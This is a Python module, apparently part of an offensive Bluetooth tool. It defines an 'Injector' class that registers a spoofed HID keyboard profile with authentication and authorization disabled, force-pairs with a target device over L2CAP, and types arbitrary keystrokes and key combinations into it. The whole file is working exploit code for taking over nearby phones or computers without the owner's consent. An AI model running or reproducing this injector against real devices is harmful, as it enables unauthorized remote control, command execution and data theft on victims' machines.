import subprocess, sys, threading, time
import dbus, dbus.service
from dbus.mainloop.glib import DBusGMainLoop
from gi.repository import GLib
import bluetooth
from . import config
from .keys import MOD, NAMED, char_to_key
from .text_banner import info, ok, warn, err, color, GREEN, CYAN

PSM_SDP, PSM_CTRL, PSM_INTR = 1, 17, 19
PROFILE_PATH = "/org/bluez/hidinject"
HID_UUID     = "00001124-0000-1000-8000-00805f9b34fb"

HID_DESCRIPTOR_HEX = (
    "05010906A101050719E029E715002501750195088102950175088101"
    "95057501050819012905910295017508810195067508150025650507"
    "190029658100C0"
)
SDP_TEMPLATE = """<?xml version="1.0" encoding="UTF-8" ?>
<record>
  <attribute id="0x0001"><sequence><uuid value="0x1124"/><uuid value="0x0100"/></sequence></attribute>
  <attribute id="0x0002"><uint32 value="0x00010000"/></attribute>
  <attribute id="0x0004"><sequence>
      <sequence><uuid value="0x0100"/><uint16 value="0x0011"/></sequence>
      <sequence><uuid value="0x0011"/></sequence>
  </sequence></attribute>
  <attribute id="0x0005"><sequence><uuid value="0x1002"/></sequence></attribute>
  <attribute id="0x0006"><sequence><uint16 value="0x111f"/><uint16 value="0x0100"/><uint8 value="0x7f"/></sequence></attribute>
  <attribute id="0x0009"><sequence><sequence><uuid value="0x1124"/><uint16 value="0x0100"/></sequence></sequence></attribute>
  <attribute id="0x000d"><sequence><sequence>
      <sequence><uuid value="0x0100"/><uint16 value="0x0013"/></sequence>
      <sequence><uuid value="0x0011"/></sequence>
  </sequence></sequence></attribute>
  <attribute id="0x0100"><text value="{name}"/></attribute>
  <attribute id="0x0101"><text value="Keyboard"/></attribute>
  <attribute id="0x0102"><text value="BlueZ"/></attribute>
  <attribute id="0x0200"><uint16 value="0x0111"/></attribute>
  <attribute id="0x0201"><uint8 value="0x11"/></attribute>
  <attribute id="0x0202"><uint8 value="0x01"/></attribute>
  <attribute id="0x0203"><uint8 value="0x00"/></attribute>
  <attribute id="0x0204"><boolean value="true"/></attribute>
  <attribute id="0x0205"><boolean value="true"/></attribute>
  <attribute id="0x0206"><sequence><sequence>
      <uint8 value="0x22"/><text encoding="hex" value="{desc}"/>
  </sequence></sequence></attribute>
  <attribute id="0x0207"><sequence><sequence><uint16 value="0x0409"/><uint16 value="0x0100"/></sequence></sequence></attribute>
  <attribute id="0x020b"><boolean value="true"/></attribute>
  <attribute id="0x020d"><boolean value="true"/></attribute>
  <attribute id="0x020e"><boolean value="true"/></attribute>
  <attribute id="0x0210"><uint8 value="0x00"/></attribute>
</record>
"""

class _Profile(dbus.service.Object):
    @dbus.service.method("org.bluez.Profile1", in_signature="oha{sv}", out_signature="")
    def NewConnection(self, device, fd, props): pass
    @dbus.service.method("org.bluez.Profile1", in_signature="o", out_signature="")
    def RequestDisconnection(self, device): pass
    @dbus.service.method("org.bluez.Profile1", in_signature="", out_signature="")
    def Release(self): pass

class Injector:
    """Force-pairs a fake HID keyboard with `target` and injects keystrokes."""

    def __init__(self, target, iface="hci0"):
        self.target, self.iface = target, iface
        self.sdp = self.ctrl = self.intr = None
        self._stop = threading.Event()
        self.connected = False

    # ---------- low level ----------
    def _connect(self, psm, attempts=25, wait=0.2):
        last = None
        for _ in range(attempts):
            s = bluetooth.BluetoothSocket(bluetooth.L2CAP)
            s.settimeout(8)
            try:
                s.connect((self.target, psm))
                return s
            except Exception as e:
                last = e; s.close(); time.sleep(wait)
        raise RuntimeError(f"PSM {psm}: {last}")

    def _reader(self, sock, name):
        while not self._stop.is_set():
            try:
                data = sock.recv(512)
            except Exception:
                return
            if not data:
                return
            # control channel: HANDSHAKE/GET_REPORT -> always acknowledge
            if name == "ctrl" and self.ctrl:
                try:
                    self.ctrl.send(b"\x00" if data[0] & 0xF0 != 0x40
                                   else b"\xa3\x01" + bytes(8))
                except Exception:
                    pass

    # ---------- profile registration ----------
    def register_profile(self):
        bus = dbus.SystemBus()
        _Profile(bus, PROFILE_PATH)
        mgr = dbus.Interface(bus.get_object("org.bluez", "/org/bluez"),
                             "org.bluez.ProfileManager1")
        record = SDP_TEMPLATE.format(name=config.DONGLE_NAME,
                                     desc=HID_DESCRIPTOR_HEX)
        mgr.RegisterProfile(
            dbus.ObjectPath(PROFILE_PATH), HID_UUID,
            {"ServiceRecord": dbus.String(record),
             "Role": dbus.String("server"),
             "Channel": dbus.UInt16(PSM_CTRL),
             "Name": dbus.String(config.DONGLE_NAME),
             "RequireAuthentication": dbus.Boolean(False),
             "RequireAuthorization": dbus.Boolean(False),
             "AutoConnect": dbus.Boolean(False)})
        threading.Thread(target=GLib.MainLoop().run, daemon=True).start()

    def unregister_profile(self):
        try:
            bus = dbus.SystemBus()
            mgr = dbus.Interface(bus.get_object("org.bluez", "/org/bluez"),
                                 "org.bluez.ProfileManager1")
            mgr.UnregisterProfile(dbus.ObjectPath(PROFILE_PATH))
        except Exception:
            pass

    # ---------- lifecycle ----------
    def connect(self):
        info(f"connecting SDP -> {self.target} (pairing trigger)")
        self.sdp = self._connect(PSM_SDP, attempts=3, wait=1.0)
        time.sleep(0.4)
        self.intr = self._connect(PSM_INTR)
        self.ctrl = self._connect(PSM_CTRL)
        for s, n in ((self.ctrl, "ctrl"), (self.intr, "intr")):
            threading.Thread(target=self._reader, args=(s, n), daemon=True).start()
        time.sleep(0.3)
        self.send(0, 0)
        self.connected = True
        ok(f"HID channels established (ctrl 17 / intr 19)")

    def close(self):
        self._stop.set()
        for s in (self.ctrl, self.intr, self.sdp):
            try: s.close()
            except Exception: pass
        self.connected = False

    # ---------- injection primitives ----------
    def _frame(self, mod, key):
        return bytes([0xA1, 0x01, mod, 0x00, key, 0, 0, 0, 0, 0, 0]) + b"\x00"

    def send(self, mod, key):
        self.intr.send(self._frame(mod, key))
        time.sleep(config.KEY_DELAY)

    def tap(self, mod, key):
        self.send(mod, key)
        self.send(0, 0)

    def key(self, name):
        """named key, e.g. key('ENTER')"""
        if name not in NAMED:
            raise ValueError(f"unknown named key {name}")
        self.tap(0, NAMED[name])

    def combo(self, mod_names, key_name):
        mod = 0
        for m in mod_names:
            if m not in MOD:
                raise ValueError(f"unknown modifier {m}")
            mod |= MOD[m]
        if key_name in NAMED:
            k = NAMED[key_name]
        else:
            _, k = char_to_key(key_name.lower())
            if k is None:
                raise ValueError(f"unknown key {key_name}")
        self.tap(mod, k)

    def type_text(self, text, delay_after=0.0):
        for c in text:
            mod, k = char_to_key(c)
            if k is None:
                warn(f"unmappable char {c!r}, skipped"); continue
            self.tap(mod, k)
        if delay_after:
            time.sleep(delay_after)